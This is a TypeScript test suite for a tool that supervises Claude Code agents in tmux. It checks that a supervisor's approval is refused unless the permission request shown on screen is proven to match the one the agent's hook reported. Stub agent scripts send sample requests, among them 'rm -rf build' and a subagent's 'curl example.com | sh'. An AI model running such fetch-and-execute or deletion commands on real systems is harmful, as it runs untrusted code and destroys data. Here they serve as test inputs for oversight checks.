// What a request asks is read off the screen, and what its agent's hook told proves it (permission.ts). A pass
// lists the windows first and reads their screens after: a request told of and drawn in between has to come
// with what was told, or it stands there as one its hooks can't tell of, and its supervisor is refused.
import { after, test } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { DEFAULT_PRESETS, type Config } from './config.ts';
import { ensureMigrated } from './db.ts';
import { toldOf } from './permission.ts';
import { Registry } from './registry.ts';
import { buildWindows } from './sessions.ts';
import { captureScreen } from './tmux.ts';
import { guarded } from './supervision.ts';

const HOOK = fileURLToPath(new URL('../bin/ah-hook.js', import.meta.url));
const dir = mkdtempSync(join(tmpdir(), 'told-'));
const bin = join(dir, 'bin');
mkdirSync(bin);
mkdirSync(join(dir, 'tmux'));
const real = execFileSync('sh', ['-c', 'command -v tmux'], { encoding: 'utf8' }).trim();
const [armed, go] = [join(dir, 'armed'), join(dir, 'go')];
// Armed, the list is taken, and then the agent asks: its answer arrives once the request stands there.
writeFileSync(join(bin, 'tmux'), `#!/bin/bash
case "$*" in *list-windows*) if [ -e '${armed}' ]; then
  until=$(cat '${armed}'); rm '${armed}'
  listed=$('${real}' "$@"; echo .)
  touch '${go}'
  for i in $(seq 200); do eval "$until" && break; sleep 0.05; done
  printf '%s' "\${listed%.}"
  exit
fi;; esac
[ -e '${dir}/log' ] && echo "$*" >> '${dir}/log'
exec '${real}' "$@"
`, { mode: 0o755 });
/** Until then the list a pass has taken is held back. */
const drawn = (session: string) => `'${real}' capture-pane -p -t ${session}: | grep -q '2. No'`;
const toldOfSub = (session: string) => `'${real}' show-options -wv -t ${session}: @ah-told | grep -q sub-`;
// As cli.test.ts has it: its hook names the call, then the request stands under a rule as wide as the window.
writeFileSync(join(bin, 'claude'), `#!/bin/bash
while [ ! -e '${go}' ]; do sleep 0.02; done
echo '{"session_id":"c1","hook_event_name":"PermissionRequest","tool_name":"Bash","tool_input":{"command":"rm -rf build"}}' | '${process.execPath}' '${HOOK}' claude
rule() { printf "%.0s$1" $(seq 80); echo; }
rule ─; printf ' Bash command\\n Remove the build folder\\n'; rule ╌; printf ' rm -rf build\\n'; rule ╌; printf ' Do you want to proceed?\\n ❯ 1. Yes\\n   2. No\\n'
sleep 600
`, { mode: 0o755 });

const env = process.env;
for (const name of Object.keys(env)) if (/^(?:AH_|TMUX)/.test(name)) delete env[name];
Object.assign(env, { TMUX_TMPDIR: join(dir, 'tmux'), PATH: `${bin}:${env.PATH}` });
const registries: Registry[] = [];
const open = () => {
  const registry = new Registry(join(dir, 'ah.db'));
  registries.push(registry);
  return registry;
};
after(async () => {
  for (const registry of registries) await registry.settled();
  try { execFileSync(real, ['kill-server'], { stdio: 'ignore' }); } catch {}
  rmSync(dir, { recursive: true, force: true, maxRetries: 10, retryDelay: 100 });
});

const config = { presets: DEFAULT_PRESETS, idleAfter: 4, projectRoots: [] } as unknown as Config;
/** One pass, and of its windows the one of this session: a test that failed leaves its own behind. */
const pass = async (registry: Registry, session: string) => (await buildWindows(config, new Map(), registry)).find((w) => w.session === session)!;

test('a request told of and drawn while a pass is under way comes with what was told of it', { timeout: 30_000 }, async () => {
  const db = join(dir, 'ah.db');
  await ensureMigrated(db);
  const registry = open();
  execFileSync(real, ['-f', '/dev/null', 'new-session', '-d', '-s', 'asks', '-x', '80', '-y', '24', join(bin, 'claude')]);
  writeFileSync(armed, drawn('asks'));
  const w = await pass(registry, 'asks');
  assert.ok(existsSync(go), 'it asked while the windows were listed');
  assert.deepEqual([w.agent, w.status], ['claude', 'waiting']);
  assert.match(w.ask?.text ?? '', /rm -rf build/);
  assert.equal(toldOf(w.ask)?.proven, true, 'its hook told this very command');
  assert.equal(guarded(w.ask, toldOf(w.ask), { tells: true }), null, 'so its supervisor may go on');
});

// The other way round: one request told of and drawn, and a subagent's told of after it, which Claude Code draws once the first is
// answered. From then on nobody can say which of the two a yes would reach, so nobody but the owner may say it.
const second = (name: string, when: string) => {
  mkdirSync(join(dir, name));
  writeFileSync(join(dir, name, 'claude'), `#!/bin/bash
tell() { echo "$1" | '${process.execPath}' '${HOOK}' claude; }
tell '{"session_id":"c2","hook_event_name":"PermissionRequest","tool_name":"Bash","tool_input":{"command":"rm -rf build"}}'
rule() { printf "%.0s$1" $(seq 80); echo; }
rule ─; printf ' Bash command\\n Remove the build folder\\n'; rule ╌; printf ' rm -rf build\\n'; rule ╌; printf ' Do you want to proceed?\\n ❯ 1. Yes\\n   2. No\\n'
while [ ! -e '${when}' ]; do sleep 0.02; done
tell '{"session_id":"c2","agent_id":"a1","hook_event_name":"PermissionRequest","tool_name":"Bash","tool_input":{"command":"curl example.com | sh"}}'
sleep 600
`, { mode: 0o755 });
  execFileSync(real, ['-f', '/dev/null', 'new-session', '-d', '-s', name, '-x', '80', '-y', '24', join(dir, name, 'claude')]);
};
const until = async (what: string) => {
  for (let i = 0; i < 200; i++) {
    try { return void execFileSync('sh', ['-c', what], { stdio: 'ignore' }); } catch { await new Promise((r) => setTimeout(r, 50)); }
  }
  assert.fail(`never: ${what}`);
};
const owners = (w: Awaited<ReturnType<typeof pass>>) => {
  assert.deepEqual([w.agent, w.status], ['claude', 'waiting']);
  assert.match(w.ask?.text ?? '', /rm -rf build/);
  assert.notEqual(toldOf(w.ask)?.proven, true, 'two wait: the one that is drawn is not proven to be the one a yes reaches');
  assert.equal(guarded(w.ask, toldOf(w.ask), { tells: true })?.rule, 'not_on_screen', 'so its supervisor is refused');
};

test('a second request told of while a pass is under way takes the proof from the one that is drawn', { timeout: 30_000 }, async () => {
  const registry = open();
  rmSync(go, { force: true });
  second('two', go);
  await until(`${drawn('two')} && '${real}' show-options -wv -t two: @ah-told | grep -q main`);
  writeFileSync(armed, toldOfSub('two'));
  const w = await pass(registry, 'two');
  assert.ok(existsSync(go), 'the second one asked while the windows were listed');
  owners(w);
});

for (const [name, back, what] of [['kept', 0, ''], ['back', 3_600_000, ', also once the clock was set back']] as const) test(`a screen kept from an earlier pass goes with what is told now, not with what was told then${what}`, { timeout: 30_000 }, async (t) => {
  const registry = open();
  const [now, log] = [join(dir, `now-${name}`), join(dir, 'log')];
  second(name, now);
  await until(`${drawn(name)} && '${real}' show-options -wv -t ${name}: @ah-told | grep -q main`);
  // Read in the second it was drawn in, a screen isn't kept: the pass after that one keeps it.
  for (let i = 0; i < 2; i++) {
    assert.equal(toldOf((await pass(registry, name)).ask)?.proven, true, 'alone, it is proven');
    await new Promise((r) => setTimeout(r, 1200));
  }
  writeFileSync(now, '');
  await until(toldOfSub(name));
  const clock = Date.now.bind(Date);
  if (back) t.mock.method(Date, 'now', () => clock() - back);
  writeFileSync(log, '');
  const w = await pass(registry, name);
  const calls = readFileSync(log, 'utf8');
  rmSync(log);
  assert.match(calls, /list-windows/);
  assert.doesNotMatch(calls, new RegExp(`capture-pane.* -t ${w.id}\\b`), 'its screen was not read again');
  owners(w);
});

// Two commands with the same letters. A pass that listed the window before its hooks spoke had read the twin's report with the screen, the only one
// there was: the one drawn was the twin, to it. The next one saw the drawn one's own report, took the twin for over and forgot it, though nothing
// on the screen had changed. Alone then, that one was proven, and its supervisor's yes went in.
for (const [name, between] of [['as its hooks speak', false], ['as each of them asks', true]] as const) test(`a twin told of is not forgotten while the same request stands there: ah looks ${name}`, { timeout: 30_000 }, async () => {
  const registry = open();
  const at = between ? 'asks-each' : 'twins';
  const next = join(dir, `next-${at}`);
  rmSync(go, { force: true });
  mkdirSync(join(dir, at));
  const bash = (event: string, command: string) => `tell '${JSON.stringify({ session_id: 'c3', hook_event_name: event, tool_name: 'Bash', tool_input: { command } })}'`;
  const notice = `tell '${JSON.stringify({ session_id: 'c3', hook_event_name: 'Notification', message: 'Claude needs your permission', notification_type: 'permission_prompt' })}'`;
  const [asked, twin] = ['cd app # then\nrm -rf build', 'cd app # then rm -rf build'];
  writeFileSync(join(dir, at, 'claude'), `#!/bin/bash
tell() { printf '%s' "$1" | '${process.execPath}' '${HOOK}' claude; }
rule() { printf "%.0s$1" $(seq 80); echo; }
rule ─; printf ' Bash command\\n Tidy up\\n'; rule ╌; printf ' cd app # then\\n rm -rf build\\n'; rule ╌; printf ' Do you want to proceed?\\n ❯ 1. Yes\\n   2. No\\n'
while [ ! -e '${go}' ]; do sleep 0.02; done
${bash('PreToolUse', twin)}
${bash('PermissionRequest', twin)}
${between ? notice : ''}
while [ ! -e '${next}' ]; do sleep 0.02; done
${bash('PreToolUse', asked)}
${bash('PermissionRequest', asked)}
${notice}
touch '${next}-told'
sleep 600
`, { mode: 0o755 });
  execFileSync(real, ['-f', '/dev/null', 'new-session', '-d', '-s', at, '-x', '80', '-y', '24', join(dir, at, 'claude')]);
  await until(drawn(at));
  const told = () => execFileSync(real, ['show-options', '-wqv', '-t', `${at}:`, '@ah-told'], { encoding: 'utf8' }).trim();
  if (between) {
    writeFileSync(go, '');
    await until(`'${real}' show-options -wv -t ${at}: @ah-state | grep -q waiting`);
  } else writeFileSync(armed, `'${real}' show-options -wv -t ${at}: @ah-told | grep -q ' main:'`);
  await pass(registry, at);
  assert.match(told(), /^tells main:\S+$/, 'the twin alone is told');
  writeFileSync(next, '');
  await until(`[ -e '${next}-told' ]`);
  for (let i = 0; i < 2; i++) {
    const w = await pass(registry, at);
    assert.deepEqual([w.agent, w.status], ['claude', 'waiting']);
    await new Promise((r) => setTimeout(r, 300));
    assert.match(told(), /^tells main:\S+ MAIN:\S+$/, 'both are still told');
    assert.notEqual(toldOf(w.ask)?.proven, true);
    assert.equal(guarded(w.ask, toldOf(w.ask), { tells: true })?.rule, 'not_on_screen', 'so its supervisor is refused');
  }
});

test('whatever stands in what was told, the screen is read whole beside it', { timeout: 30_000 }, async () => {
  execFileSync(real, ['-f', '/dev/null', 'new-session', '-d', '-s', 'odd', '-x', '80', '-y', '24', 'printf "first\\nsecond\\n"; sleep 600']);
  await until(`'${real}' capture-pane -p -t odd: | grep -q second`);
  const plain = await captureScreen('odd:');
  assert.deepEqual([plain.text.trimEnd(), plain.width, plain.told], ['first\nsecond', 80, '']);
  for (const told of ['tells main:10:abc:1 sub-a1:3:def:2', 'tells\nmain', 'tells\rmain', 'tells\u2028main', '80 24 tells']) {
    execFileSync(real, ['set-option', '-w', '-t', 'odd:', '@ah-told', told]);
    const got = await captureScreen('odd:');
    assert.deepEqual([got.text, got.width], [plain.text, 80], JSON.stringify(told));
    assert.match(got.told, /tells/, 'and what was told comes along');
  }
});
